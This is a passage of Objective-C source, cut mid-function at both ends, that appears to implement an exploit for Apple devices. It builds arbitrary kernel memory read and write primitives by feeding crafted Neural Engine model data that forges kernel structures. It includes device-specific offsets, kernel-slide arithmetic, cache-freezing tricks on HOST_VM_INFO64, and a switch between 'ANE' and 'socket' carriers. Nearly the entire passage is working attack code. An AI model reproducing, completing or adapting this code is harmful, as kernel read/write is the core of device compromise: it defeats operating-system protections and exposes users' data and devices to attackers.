    _exactDescriptorVectorNeedsRepair = NO;
    return YES;
}

- (BOOL)write64ExactAtAddress:(uint64_t)address
                         value:(uint64_t)value
                         error:(NSError **)error {
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    uint64_t targetEnd = 0;
    if (__builtin_add_overflow(address, 8ULL, &targetEnd) ||
        !IsCanonicalKernelAddress(targetEnd - 1)) {
        return [self fail:@"write64_exact target window overflow"
                         code:29 error:error];
    }
    const BOOL h12DirectZero = UsesH12NativeReadCarrier(_profile) && value == 0;
    if (UsesComposedExactWrite(_profile) && !h12DirectZero) {
        // Clear the target first so the unsigned-max carrier produces the
        // requested value exactly. UINT64_MAX needs no destructive clear.
        const BOOL transientTargetZero = value != UINT64_MAX;
        BOOL issued = transientTargetZero ?
            [self composedWrite64AtAddress:address value:value error:error] :
            [self write64MaxAtAddress:address value:value error:error];
        if (!issued) return NO;
        // H18 loadModelData can return before the final mapped store is
        // visible. Its hardware-bounded completion window does not apply to
        // the synchronous H12 post-store reject.
        if (_profile->zeroMapCount == 2) {
            usleep(1200 * 1000);
        }
        return YES;
    }
    if (!_exactScratchReady &&
        ![self prepareExactWriteScratchWithError:error]) return NO;

    // The interval check in the type-9 helper uses [value, value+1).  The
    // sole wrapping value cannot satisfy that comparison, but the old max
    // primitive writes UINT64_MAX exactly without a destructive zero.
    if (value == UINT64_MAX) {
        if (![self write64MaxAtAddress:address value:value error:error]) return NO;
        return YES;
    }

    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptor =
        base + kExactBindSentinelDescriptorOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    uint64_t traceCounter = 0;
    if (__builtin_add_overflow(_profile->traceRingCounter, self.slide,
                               &traceCounter) ||
        !IsCanonicalKernelAddress(traceCounter) ||
        (!h12DirectZero &&
         ![self zero64AtAddress:traceCounter error:error])) {
        _exactScratchReady = NO;
        return NO;
    }

    if (_exactDescriptorVectorNeedsRepair) {
        const uint64_t repairOffsets[] = {
            kReadAuxLinkOffset,
            kReadEnvelopeOffset,
        };
        for (NSUInteger i = 0;
             i < sizeof(repairOffsets) / sizeof(repairOffsets[0]); ++i) {
            if (![self composedWrite64AtAddress:base + repairOffsets[i]
                                           value:descriptor
                                           error:error]) {
                _exactScratchReady = NO;
                return NO;
            }
        }
        _exactDescriptorVectorNeedsRepair = NO;
    }

    struct {
        uint64_t address;
        uint64_t value;
    } controls[32] = {0};
    NSUInteger controlCount = 0;
#define EXACT_CONTROL(a, v) \
    do { controls[controlCount++] = (__typeof__(controls[0])){(a), (v)}; } while (0)
    if (!h12DirectZero) {
        EXACT_CONTROL(context + 0xd0, value);
        EXACT_CONTROL(descriptor + 0x70, value);
        if (_profile->exactBindVectorOffset != 0) {
            EXACT_CONTROL(bindDescriptor + 0x70, value);
        }
    }
        // ca9afc treats +0x118/+0x120 as a contiguous output range and
        // ca9b14 stores directly at begin[index], not through an element.
    EXACT_CONTROL(procedure + 0x118, address);
    EXACT_CONTROL(procedure + 0x120, targetEnd);
    EXACT_CONTROL(logVector + 0x10, logBuffer);
    // This must be the final composed control: output parsing loops while
    // procedure+0xa0 exceeds its next descriptor index.
    EXACT_CONTROL(procedure + 0xa0, 1);
#undef EXACT_CONTROL
    NSCAssert(controlCount <= sizeof(controls) / sizeof(controls[0]),
              @"exact control write table overflow");
    for (NSUInteger i = 0;
         i < controlCount; ++i) {
        BOOL h12SmallControl = h12DirectZero &&
            controls[i].value == 1 &&
            controls[i].address == procedure + 0xa0;
        BOOL controlWritten = h12SmallControl ?
            [self write64MaxAtAddress:controls[i].address
                                value:controls[i].value error:error] :
            [self composedWrite64AtAddress:controls[i].address
                                      value:controls[i].value error:error];
        if (!controlWritten) {
            _exactScratchReady = NO;
            return NO;
        }
    }
    // H18 reports a completed composed load before its final stores are
    // necessarily visible.  On a repeated exact invocation, procedure+0x40's
    // vector current still contained the prior post-append cursor when the
    // carrier started, so d395a8 treated it as full and attempted to free the
    // forged end pointer.  Let every control store, especially logVector+0x10,
    // become visible before consuming the graph.
    if (_profile->zeroMapCount == 2) {
        usleep(1200 * 1000);
    }

    if (_exactWriteTemplate.length != 81920 ||
        Read64(_exactWriteTemplate, 0xd8) != 0x33c0 ||
        Read32(_exactWriteTemplate, 0xec) != 406 ||
        Read32(_exactWriteTemplate, 0xbcc) != 126 ||
        Read32(_exactWriteTemplate, 0xbd0) != 0x3000 ||
        Read32(_exactWriteTemplate, 0x6600) != 97 ||
        Read32(_exactWriteTemplate, 0x6734) != 98 ||
        Read32(_exactWriteTemplate, 0x6d38) != 103 ||
        Read32(_exactWriteTemplate, 0x6e6c) != 104 ||
        Read32(_exactWriteTemplate, 0x6fa0) != 165 ||
        Read32(_exactWriteTemplate, 0x70d4) != 166 ||
        Read32(_exactWriteTemplate, 0x6638) != 0 ||
        Read32(_exactWriteTemplate, 0x676c) != 0 ||
        Read32(_exactWriteTemplate, 0x6d70) != 0 ||
        Read32(_exactWriteTemplate, 0x6ea4) != 0 ||
        Read32(_exactWriteTemplate, 0x6fd8) != 0 ||
        Read32(_exactWriteTemplate, 0x710c) != 0 ||
        Read32(_exactWriteTemplate, 0x71dc) != 0x675 ||
        Read32(_exactWriteTemplate, 0x71e0) != 0 ||
        Read32(_exactWriteTemplate, 0x71e4) != 0x676 ||
        Read32(_exactWriteTemplate, 0x71e8) != 0 ||
        Read64(_exactWriteTemplate, 0x5158) != 0xf8) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact template scalar mismatch"
                         code:29 error:error];
    }
    NSMutableData *model = [_exactWriteTemplate mutableCopy];
    // H16 reloads the caller's procedure pointer from main-sp+0xe0, while
    // H18 reloads it from main-sp+0xd8.  Each output plane advances four
    // bytes, so the persistent caller-stack overwrite moves back two planes
    // on H18.  The callee-saved x22/x19 lanes remain 97/98 and 103/104.
    const BOOL h18ExactLayout = _profile->zeroMapCount == 2;
    const uint32_t callerProcedureLowPlane = h18ExactLayout ? 163 : 165;
    const uint32_t callerProcedureHighPlane =
        callerProcedureLowPlane + 1;
    BOOL patched =
        Write32(model, 0x6638, (uint32_t)context) &&
        Write32(model, 0x676c, (uint32_t)(context >> 32)) &&
        Write32(model, 0x6d70, (uint32_t)procedure) &&
        Write32(model, 0x6ea4, (uint32_t)(procedure >> 32)) &&
        Write32(model, 0x6fd8, (uint32_t)procedure) &&
        Write32(model, 0x710c, (uint32_t)(procedure >> 32)) &&
        Write32(model, 0x6fa0, callerProcedureLowPlane) &&
        Write32(model, 0x70d4, callerProcedureHighPlane) &&
        Write64(model, 0x5158, 0);
    if (!patched) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact model patch failed"
                         code:29 error:error];
    }

    KRWModelLoadResult *result = [_transport loadModelData:model
        operation:KRWModelOperationExactWrite error:error];
    if (!result ||
        ![self expectedFailResult:result op:@"write64_exact" error:error]) {
        _exactScratchReady = NO;
        if (!result && error && !*error) {
            [self fail:@"write64_exact transport failure" code:29 error:error];
        }
        return NO;
    }
    // Every direct exact invocation borrows the read graph's aux/envelope
    // links for its descriptor vector. Force the next read to republish the
    // complete graph instead of retargeting a context whose links were lost.
    _readContextReady = NO;
    return YES;
}

#pragma mark - Read relay

- (BOOL)prepareReadContextForTarget:(uint64_t)address
                              error:(NSError **)error {
    uint64_t targetEnd = 0;
    if (!IsCanonicalKernelAddress(address) || (address & 3) || address < 0x40 ||
        __builtin_add_overflow(address, 0x30ULL, &targetEnd) ||
        !IsCanonicalKernelAddress(targetEnd)) {
        return [self fail:[NSString stringWithFormat:
            @"ANE read target is not a canonical guarded address: %@",
            Hex64(address)]
                         code:30 error:error];
    }

    uint64_t f = self.scratchAddress;
    uint64_t childA = f + kScratchChildAOffset;
    uint64_t childB = f + kScratchChildBOffset;
    const BOOL h12NativeReadCarrier = UsesH12NativeReadCarrier(_profile);
    uint64_t aux = f + kScratchAuxOffset;
    uint64_t counter = _profile->traceRingCounter + self.slide;
    uint64_t envelope = address - 0x40;
    uint64_t scratchEnd = 0;
    uint64_t staticScratchEnd = 0;
    uint64_t readEnd = 0;
    uint64_t childEnd = 0;
    const BOOL hasPostObjectLink =
        _profile->readPostObjectLinkOffset != 0;
    const BOOL resetTraceCounter =
        !__builtin_add_overflow(_profile->scratchBase,
                                _profile->scratchSize,
                                &staticScratchEnd) &&
        _profile->scratchBase < _profile->traceRingCounter &&
        staticScratchEnd > _profile->traceRingBase;
    if (h12NativeReadCarrier) {
        uint64_t relay = 0;
        uint64_t relayEnd = 0;
        if (__builtin_add_overflow(_profile->hostVMInfo64DataBase,
                                   self.slide, &relay) ||
            __builtin_add_overflow(relay, _profile->hostVMInfo64Size,
                                   &relayEnd) ||
            __builtin_add_overflow(relay, 0x28ULL, &aux) ||
            aux + 0x4c > relayEnd) {
            return [self fail:@"H11 read-gate relay is outside HOST_VM_INFO64"
                             code:31 error:error];
        }
    }
    if (hasPostObjectLink &&
        ((_profile->readPostObjectLinkOffset & 7) != 0 ||
         _profile->readPostObjectLinkOffset >
             kReadAuxLinkOffset - 2 * sizeof(uint64_t))) {
        return [self fail:@"profile read post-object pair is outside the forged context"
                         code:31 error:error];
    }
    if (__builtin_add_overflow(f, _profile->scratchSize, &scratchEnd) ||
        __builtin_add_overflow(f, 0x2758ULL, &readEnd) ||
        __builtin_add_overflow(f, 0x6faULL, &childEnd) ||
        readEnd > scratchEnd || childEnd > scratchEnd) {
        return [self fail:@"forged context exceeds pinned writable scratch"
                         code:31 error:error];
    }
    if (_readContextReady) {
        if (resetTraceCounter) {
            if (![self zero64AtAddress:counter error:error]) return NO;
        }
        if (_readContextEnvelope != envelope) {
            if (hasPostObjectLink) {
                uint64_t postObjectLink =
                    f + _profile->readPostObjectLinkOffset;
                if (![self composedWrite64AtAddress:
                        postObjectLink + sizeof(uint64_t)
                                               value:envelope
                                               error:error]) return NO;
            }
            if (![self composedWrite64AtAddress:f + kReadEnvelopeOffset
                                           value:envelope
                                           error:error]) return NO;
            _readContextEnvelope = envelope;
        }
        return YES;
    }

    // Profiles that still place scratch in the graphics trace tail reset its
    // index first. H11 uses kernel linker padding, so it must not mutate that
    // unrelated live trace state. Only fields proven reachable from the
    // ca6d24 success path are written after this point.
    if (resetTraceCounter) {
        if (![self zero64AtAddress:counter error:error]) return NO;
    }
    const uint64_t zeroFields[] = {
        f + 0xa0, f + 0xb0, f + 0xf0, f + 0x218, f + 0x238,
        childA + 0x198,
        childB + 0x40, childB + 0x60,
        aux + 0xa0, aux + 0xa8,
    };
    // H12's native zero carrier is transient: after the store, its successful
    // completion can republish small parser values into the target. The exact
    // build's linker tail is zero-filled by the Mach-O loader and has no
    // runtime owner, so preserve those zeros instead of "arming" them with a
    // carrier that would turn a post-copy null check into a bad pointer.
    const NSUInteger zeroFieldCount = h12NativeReadCarrier ? 0 :
        sizeof(zeroFields) / sizeof(zeroFields[0]);
    for (NSUInteger i = 0; i < zeroFieldCount; ++i) {
        if (![self zero64AtAddress:zeroFields[i] error:error]) return NO;
    }
    if (![self composedWrite64AtAddress:f + 0x28 value:childA error:error]) return NO;
    if (![self composedWrite64AtAddress:f + 0x30 value:childB error:error]) return NO;
    if (!h12NativeReadCarrier) {
        if (![self composedWrite64AtAddress:aux + 0x48
                                       value:0x100 error:error]) return NO;
    }
    if (hasPostObjectLink) {
        uint64_t postObjectLink = f + _profile->readPostObjectLinkOffset;
        if (![self composedWrite64AtAddress:postObjectLink
                                       value:aux error:error]) return NO;
        if (![self composedWrite64AtAddress:postObjectLink + sizeof(uint64_t)
                                       value:envelope error:error]) return NO;
    }
    _exactDescriptorVectorNeedsRepair = YES;
    if (![self composedWrite64AtAddress:f + kReadAuxLinkOffset
                                   value:aux error:error]) return NO;
    if (![self composedWrite64AtAddress:f + kReadEnvelopeOffset
                                   value:envelope error:error]) return NO;
    _readContextEnvelope = envelope;
    _readContextReady = YES;
    return YES;
}

- (BOOL)aneRead64AtAddress:(uint64_t)address
                     value:(uint64_t *)value
                     error:(NSError **)error {
    if (!self.ready && ![self initializeWithError:error]) return NO;
    if (![self prepareReadContextForTarget:address error:error]) return NO;
    const BOOL h12NativeReadCarrier =
        UsesH12NativeReadCarrier(_profile);
    if ((h12NativeReadCarrier &&
         (!_nativeReadLayoutReady ||
          !H12NativeReadCarrierMatchesProfile(
              _readTemplate, _profile, &_nativeReadLayout))) ||
        (!h12NativeReadCarrier &&
         (!_genericReadLayoutReady ||
          !GenericReadCarrierMatchesProfile(
              _readTemplate, _profile, &_genericReadLayout)))) {
        return [self fail:@"read template scalar mismatch" code:32 error:error];
    }

    uint64_t relay = 0;
    uint64_t control = 0;
    uint64_t relayEnd = 0;
    uint64_t imageEnd = 0;
    if (__builtin_add_overflow(_profile->hostVMInfo64DataBase, self.slide,
                               &relay) ||
        __builtin_add_overflow(_profile->hostVMInfo64ControlBase, self.slide,
                               &control) ||
        __builtin_add_overflow(relay, _profile->hostVMInfo64Size, &relayEnd) ||
        __builtin_add_overflow(self.runtimeKernelBase, _profile->imageSize,
                               &imageEnd) ||
        relay < 0x48 || relayEnd > imageEnd || control < self.runtimeKernelBase ||
        control + 0x18 > imageEnd) {
        return [self fail:@"HOST_VM_INFO64 relay address invariant failed"
                         code:33 error:error];
    }
    // Keep every store through the profiled result register inside the owned
    // HOST_VM_INFO64 snapshot. 24B156 uses the enclosing frame's saved x27
    // (planes 235/236), while
    // 24A94425 writes its result object through saved x26 (planes 237/238).
    // Both callers place the returned halves at +0x48/+0x90. Capture all six
    // potentially touched 8-byte words below.
    uint64_t forgedReadSink = relay;
    uint32_t readSinkLowPlane = _profile->readSinkLowPlane;
    uint32_t readSinkHighPlane = _profile->readSinkHighPlane;
    if (readSinkHighPlane != readSinkLowPlane + 1 ||
        (h12NativeReadCarrier ? readSinkLowPlane != 235 :
         (readSinkLowPlane != 235 && readSinkLowPlane != 237))) {
        return [self fail:@"profile read sink planes are unsupported"
                         code:34 error:error];
    }

    NSMutableData *model = [_readTemplate mutableCopy];
    BOOL patched = NO;
    if (h12NativeReadCarrier) {
        // The exact-build carrier must keep four m00 records adjacent. The
        // profile match above also rejects the unsafe immediate-frame
        // 87/88/103/104 layout.
        patched = PatchH12NativeReadCarrier(
            _readTemplate, model, _profile, &_nativeReadLayout,
            forgedReadSink, self.scratchAddress);
    } else {
        patched = PatchGenericReadCarrier(
            _readTemplate, model, _profile, &_genericReadLayout,
            forgedReadSink, self.scratchAddress);
    }
    if (!patched) return [self fail:@"read model patch failed" code:34 error:error];

    // Sixteen back-to-back calls exceed the kernel's observed 2..10 request
    // cap. The returned bytes therefore equal slot 1's static cache. Freeze
    // its rate-limit bookkeeping before redirecting the backing pointer.
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *primeSnapshot = HostVMInfo64Copy(kHostVMInfo64PrimeCalls,
                                             &hostReturn, &hostCount);
    if (!primeSnapshot) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:35 error:error];
    }

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        NSError *ignored = nil;
        [self zero64AtAddress:control + 8 error:&ignored];
        [self zero64AtAddress:control error:&ignored];
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 cache freeze failed: %@",
            freezeError.localizedDescription ?: @"unknown"]
                         code:36 error:error];
    }

    // Take the restore baseline after the control record is frozen.
    NSData *relayBefore = HostVMInfo64Copy(1, &hostReturn, &hostCount);
    if (!relayBefore) {
        NSError *ignored = nil;
        [self zero64AtAddress:control + 8 error:&ignored];
        [self zero64AtAddress:control error:&ignored];
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 frozen baseline failed kr=0x%x count=%u",
            hostReturn, hostCount] code:37 error:error];
    }
    if (h12NativeReadCarrier) {
        // The H11 consumer reads its admission count from aux + 0x48. Point
        // aux at the owned relay's naturally zero +0x70 word, which is part
        // of the stable HOST_VM_INFO64 snapshot, rather than relying on an
        // unobservable write into the forged context.
        uint32_t gateCount = Read32(relayBefore, 0x70);
        if (gateCount > 0x100) {
            NSError *ignored = nil;
            [self zero64AtAddress:control + 8 error:&ignored];
            [self zero64AtAddress:control error:&ignored];
            return [self fail:@"H11 read-gate count exceeds 0x100"
                             code:37 error:error];
        }
    }
    NSError *transportError = nil;
    KRWModelLoadResult *result = [_transport loadModelData:model
        operation:KRWModelOperationRead
        error:&transportError];

    kern_return_t copyoutReturn = KERN_FAILURE;
    mach_msg_type_number_t copyoutCount = 0;
    NSData *relayAfter = HostVMInfo64Copy(1, &copyoutReturn, &copyoutCount);
    uint64_t decoded = relayAfter ?
        ((uint64_t)Read32(relayAfter, 0x90) << 32) |
            Read32(relayAfter, 0x48) : 0;

    // Bounded disassembly shows six potentially touched 8-byte words relative
    // to the profiled result sink: +0, +0x48, +0x90, +0xa0, +0xa8 and +0xc0.
    // Snapshot and restore all six even when an invocation preserves one.
    // Restore result-bearing words last. On H18 a later ANE cleanup load can
    // republish the combined high/count word at +0x90 while the metadata
    // restores are still running; no model load follows the final +0x90
    // restore before the frozen-cache verification snapshot.
    const NSUInteger restoreOffsets[] = {0, 0xa0, 0xa8, 0xc0, 0x48, 0x90};
    BOOL restoreIssued = YES;
    NSError *firstRestoreError = nil;
    NSData *relayRestored = nil;
    BOOL restoreVerified = NO;
    BOOL resetCurrent = YES;
    BOOL resetLast = YES;
    BOOL controlsRearmed = NO;
    NSError *resetCurrentError = nil;
    NSError *resetLastError = nil;
    const BOOL needsAsyncReadSettle =
        readSinkLowPlane == 237 || UsesComposedExactWrite(_profile);
    // H18 completes the read program asynchronously after loadModelData
    // returns. H12 also showed late +0xa0/+0xa8/+0xc0 stores after its
    // first composed restore batch. Waiting before any restore prevents
    // that cleanup from republishing owned relay bytes.
    if (needsAsyncReadSettle) {
        usleep(900 * 1000);
    }
    for (NSUInteger i = 0;
         i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
        NSUInteger offset = restoreOffsets[i];
        NSError *oneError = nil;
        // Profiles without a safe direct-exact graph restore the owned
        // relay through the bounded composed carrier. H18 alone needs
        // the batch visibility settle below.
        BOOL composedExact = UsesComposedExactWrite(_profile);
        BOOL oneRestored =
                composedExact ?
            [self composedWrite64AtAddress:relay + offset
                                      value:Read64(relayBefore, offset)
                                      error:&oneError] :
            [self write64ExactAtAddress:relay + offset
                                  value:Read64(relayBefore, offset)
                                  error:&oneError];
        if (!oneRestored) {
            restoreIssued = NO;
            if (!firstRestoreError) firstRestoreError = oneError;
        }
    }
    // A composed restore can return before its final stores are visible.
    // The metadata restores have time to land while later restores are
    // issued, but +0x48/+0x90 are last and need their own completion
    // window before comparing the frozen snapshot.
    if (needsAsyncReadSettle) {
        usleep(900 * 1000);
    }
    relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
    restoreVerified = restoreIssued && relayRestored &&
        RelayBytesEqual(relayBefore, relayRestored,
                        _profile->hostVMInfo64Size);
    // A completed read can republish owned lanes after the first restore
    // batch. Compare the snapshot, reapply only differing 8-byte words, and
    // bound the retry count.
    if (needsAsyncReadSettle && restoreIssued && relayRestored &&
        !restoreVerified) {
        for (NSUInteger attempt = 1;
             attempt <= 2 && restoreIssued && !restoreVerified;
             ++attempt) {
            for (NSUInteger i = 0;
                 i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]);
                 ++i) {
                NSUInteger offset = restoreOffsets[i];
                if (Read64(relayRestored, offset) ==
                    Read64(relayBefore, offset)) continue;
                NSError *oneError = nil;
                BOOL oneRestored = [self composedWrite64AtAddress:
                    relay + offset value:Read64(relayBefore, offset)
                    error:&oneError];
                if (!oneRestored) {
                    restoreIssued = NO;
                    if (!firstRestoreError) firstRestoreError = oneError;
                    break;
                }
            }
            if (!restoreIssued) break;
            usleep(900 * 1000);
            relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
            restoreVerified = relayRestored &&
                RelayBytesEqual(relayBefore, relayRestored,
                                _profile->hostVMInfo64Size);
        }
    }
    resetCurrent = [self zero64AtAddress:control + 8
                                    error:&resetCurrentError];
    resetLast = [self zero64AtAddress:control error:&resetLastError];
    if (h12NativeReadCarrier && resetCurrent && resetLast) {
        // H12's successful native zero program can finish publishing
        // parser bookkeeping after loadModelData returns. Do not sample
        // the rearmed cache in that completion window.
        usleep(900 * 1000);
    }
    NSData *relayRearmed = resetCurrent && resetLast ?
        HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
    controlsRearmed = relayRearmed != nil;
    if (h12NativeReadCarrier && relayRearmed) {
        // The composed restore loads themselves publish fresh H11
        // bookkeeping into +0xa0/+0xa8/+0xc0.  Those words therefore
        // cannot equal the frozen pre-read snapshot.  Resetting the
        // HOST_VM_INFO64 controls makes the owning subsystem rebuild the
        // relay. Freeze that freshly rebuilt snapshot before comparing:
        // unfrozen vm_statistics64 counters are live and need not remain
        // byte-identical even across adjacent calls.
        NSError *refreshFreezeError = nil;
        BOOL refreshFreezeLast = [self write64MaxAtAddress:control
                                                      value:UINT64_MAX
                                                      error:&refreshFreezeError];
        BOOL refreshFreezeCurrent = refreshFreezeLast &&
            [self write64MaxAtAddress:control + 8 value:0x100
                                error:&refreshFreezeError];
        NSData *relayRearmedCheck = refreshFreezeCurrent ?
            HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
        restoreVerified = refreshFreezeCurrent && relayRearmedCheck &&
            RelayBytesEqual(relayRearmed, relayRearmedCheck,
                            _profile->hostVMInfo64Size);

        // Leave the shared cache in its normal, unfrozen state even when
        // the comparison failed.
        NSError *finalCurrentError = nil;
        NSError *finalLastError = nil;
        BOOL finalCurrent = [self zero64AtAddress:control + 8
                                            error:&finalCurrentError];
        BOOL finalLast = [self zero64AtAddress:control
                                         error:&finalLastError];
        if (finalCurrent && finalLast) usleep(900 * 1000);
        resetCurrent = resetCurrent && finalCurrent;
        resetLast = resetLast && finalLast;
        controlsRearmed = finalCurrent && finalLast;
        if (!finalCurrent && !resetCurrentError)
            resetCurrentError = finalCurrentError;
        if (!finalLast && !resetLastError)
            resetLastError = finalLastError;
    }

    if (!restoreIssued) {
        return [self fail:[NSString stringWithFormat:
            @"relay restore failed: %@",
            firstRestoreError.localizedDescription ?: @"unknown"]
                         code:38 error:error];
    }
    if (!restoreVerified) {
        return [self fail:@"relay exact-restore verification failed"
                         code:39 error:error];
    }
    if (!resetCurrent || !resetLast || !controlsRearmed) {
        NSError *resetError = resetCurrentError ?: resetLastError;
        return [self fail:[NSString stringWithFormat:
            @"relay control reset failed: %@",
            resetError.localizedDescription ?: @"host_statistics64 rearm failed"]
                         code:40 error:error];
    }
    if (!result) {
        return [self fail:[NSString stringWithFormat:@"read transport failure: %@",
            transportError.localizedDescription ?: @"unknown"]
                         code:41 error:error];
    }
    if (!relayAfter) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 copyout failed kr=0x%x count=%u",
            copyoutReturn, copyoutCount] code:42 error:error];
    }
    BOOL completedLoad = !result.exceptionRaised && result.loaded &&
        result.programHandle != 0;
    BOOL relayTouched = NO;
    for (NSUInteger i = 0;
         i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
        NSUInteger offset = restoreOffsets[i];
        if (Read64(relayBefore, offset) != Read64(relayAfter, offset)) {
            relayTouched = YES;
            break;
        }
    }
    NSNumber *underlying = [result.loadError.userInfo[
        @"_ANEErrorUnderlyingStatus"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[
        @"_ANEErrorLoadStage"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL knownReject = result.loadError.code == 6 ||
        ((result.loadError.code == 53 || result.loadError.code == 59) &&
         (underlying.unsignedIntValue == 1 ||
          underlying.unsignedIntValue == 0x13) &&
         (!stage || stage.unsignedIntValue == 4));
    BOOL expectedPostStoreReject = relayTouched && !result.exceptionRaised &&
        !result.loaded && result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:
            @"com.apple.appleneuralengine"] && knownReject;
    if (!completedLoad && !expectedPostStoreReject) {
        return [self fail:[NSString stringWithFormat:
            @"kread64 rejected: loaded=%d handle=%llu low=0x%08x high=0x%08x metadata=%u/%u error=%@",
            result.loaded, result.programHandle, Read32(relayAfter, 0x48),
            Read32(relayAfter, 0x90), result.numInputs, result.numOutputs,
            result.errorChain ?: @"none"] code:43 error:error];
    }

    if (value) *value = decoded;
    return YES;
}

#pragma mark - Primitive selection

- (BOOL)activateUniversalPrimitiveWithError:(NSError **)error {
    if (_readPrimitive && _writePrimitive) return YES;
    if (!self.ready) {
        return [self fail:@"primitive activation requires completed initialization"
                         code:99 error:error];
    }

    if (![self supportsStableSocketCarrier]) {
        [self selectANEDirectPrimitives];
        [self emit:@"KRW carrier selected: ANE"];
        return YES;
    }

    NSError *carrierError = nil;
    if (![self openStableSocketCarrierWithError:&carrierError]) {
        if (error) *error = carrierError;
        return NO;
    }
    if (![self quiesceTransportWithTimeout:kActivationQuiesceTimeout
                                     error:&carrierError]) {
        NSError *closeError = nil;
        [self closeStableSocketCarrierWithError:&closeError];
        return [self fail:[NSString stringWithFormat:
            @"ANE stop failed: %@; socket cleanup: %@",
            carrierError.localizedDescription ?: @"unknown",
            closeError.localizedDescription ?: @"complete"]
                         code:99 error:error];
    }
    [self markStableSocketCarrierANEStopped];
    if (![self isStableSocketCarrierActive]) {
        return [self fail:@"socket primitive did not become active"
                         code:99 error:error];
    }
    _readPrimitive = KRWSocketRead;
    _writePrimitive = KRWSocketWrite;
    [self emit:@"KRW carrier selected: socket"];
    return YES;
}

#pragma mark - Selected buffer dispatch

- (BOOL)aneReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t end = 0;
    if (!output || !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !IsCanonicalKernelAddress(end)) {
        return [self fail:@"ANE read received an invalid kernel range"
                         code:63 error:error];
    }

    // Compose arbitrary buffers from the fixed HOST_VM_INFO64 copyout relay.
    // Each 8-byte read restores the relay before returning. The caller's
    // target is never modified.
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        if (![self aneRead64AtAddress:wordAddress value:&word error:error]) {
            return NO;
        }
        size_t wordOffset = (size_t)(cursor - wordAddress);
        size_t available = sizeof(word) - wordOffset;
        size_t amount = remaining < available ? remaining : available;
        memcpy(destination, (const uint8_t *)&word + wordOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)aneWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t last = 0;
    if (!input || !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:@"ANE write received an invalid kernel range"
                         code:71 error:error];
    }

    // Snapshot every aligned 8-byte word touched by the request and merge only
    // the caller's bytes. An 8-byte store cannot cross a 16 KiB page boundary.
    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"ANE write shadow is too large" code:73 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    uint64_t *originalWords = original.mutableBytes;
    uint64_t *desiredWords = desired.mutableBytes;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self aneRead64AtAddress:wordAddress
                             value:&originalWords[index]
                             error:error]) {
            return NO;
        }
        desiredWords[index] = originalWords[index];
    }
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] == originalWords[index]) continue;
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        [attempted addIndex:index];
        if (![self write64ExactAtAddress:wordAddress
                                   value:desiredWords[index]
                                   error:&operationError]) {
            operationOK = NO;
            break;
        }
        uint64_t observed = 0;
        if (![self aneRead64AtAddress:wordAddress value:&observed
                             error:&operationError] ||
            observed != desiredWords[index]) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:74 userInfo:@{NSLocalizedDescriptionKey:
                        @"exact 8-byte verification mismatch"}];
            }
            operationOK = NO;
            break;
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
